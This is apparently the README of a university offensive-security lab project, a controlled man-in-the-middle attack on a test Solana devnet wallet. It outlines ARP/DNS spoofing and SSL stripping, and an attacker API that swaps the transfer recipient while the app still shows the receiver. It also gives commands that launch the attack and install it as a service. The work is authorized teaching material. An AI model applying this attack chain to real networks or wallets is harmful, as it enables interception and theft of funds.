# lab-on-offensive-computer-security-fsb
Project for the Lab on Offensive Computer Security course created by FSB (group 35).

> Authorized laboratory exercise only: a controlled MITM scenario against our
> own test Solana wallet on devnet, on our own test devices, on an isolated
> network. Not for use against anyone else's device or network.

## Layout
- [`docs/SOLANA_WALLET_LAB_SPEC.md`](docs/SOLANA_WALLET_LAB_SPEC.md) — agreed design/implementation spec for the Solana wallet lab.
- [`docs/SPEC.md`](docs/SPEC.md) — original owned-phone attack lifecycle spec.
- [`simulated-api/`](simulated-api/) — FastAPI Solana **devnet** API. One codebase, two roles via `API_ROLE=normal|attacker`:
  - normal VPS copy (`https://api-lab.tera-finance.io`, real TLS) builds a transfer to the receiver;
  - attacker Kali copy builds a transfer to the attacker while `display` shows the receiver, and exposes `/attacker` + `/api/v1/attacker/status`.
- [`mobile/`](mobile/) — Flutter lab wallet: Sender + Receiver wallets with live devnet balances; signs the API-provided transaction with the sender key; no attacker info shown.
- [`attacker/`](attacker/) — Kali attack program (`python3 attack ...`): ARP + DNS spoofing (A/AAAA) + SSL-strip proxy, auto-detected Kali IP, supervised workers, journal/restore.
- [`demo-lab/`](demo-lab/) — self-contained Kali netns full-chain harness using the real Solana API roles and devnet RPC.
- [`evidence/ACCEPTANCE.md`](evidence/ACCEPTANCE.md) — acceptance record (not run yet).
- [`documented-attack-setup-and-execution.md`](documented-attack-setup-and-execution.md) — the 7-phase plan.

## Quick start

1. **Normal API (VPS)** — DNS A record `api-lab.tera-finance.io` → VPS (TTL 30–60s), ports 80/443 open:
   ```bash
   cd simulated-api
   python3 -m venv .venv && .venv/bin/pip install -r requirements.txt
   .venv/bin/python scripts/generate_attacker_wallet.py   # once; share pubkey with both copies
   cp .env.example .env   # API_ROLE=normal, ATTACKER_PUBKEY=<generated>
   sudo bash deploy/setup-normal-vps.sh   # nginx + certbot Let's Encrypt + systemd
   ```
2. **Attacker API + attack (Kali)**:
   ```bash
   cd simulated-api
   cp .env.example .env   # API_ROLE=attacker, same ATTACKER_PUBKEY
   sudo bash deploy/run-attacker-api.sh   # self-signed HTTPS :443, operator view /attacker
   cd ../attacker
   cp .env.example .env   # ATTACK_DOMAIN=api-lab.tera-finance.io
   sudo python3 attack --authorized --ssl-strip   # auto-detects Kali IP; ARP+DNS+strip
   ```
3. **Mobile wallet (Flutter)**:
   ```bash
   cd mobile
   flutter pub get
   flutter run --dart-define=API_BASE_URL=http://api-lab.tera-finance.io
   ```
   Airdrop devnet SOL to Sender, request a transaction, confirm (display shows Receiver), sign; Receiver balance stays unchanged during the attack.
4. **Full-chain local test on Kali** (no phone): `sudo bash demo-lab/netns_lab_up.sh` and follow its printed commands.
5. **Cleanup**: Ctrl+C the attack (restores forwarding/rules), `sudo bash demo-lab/netns_lab_down.sh` for demo-lab, `sudo python3 attack restore` after a crash.

Service installation for the attack program: `sudo python3 attack service install --authorized --ssl-strip`.
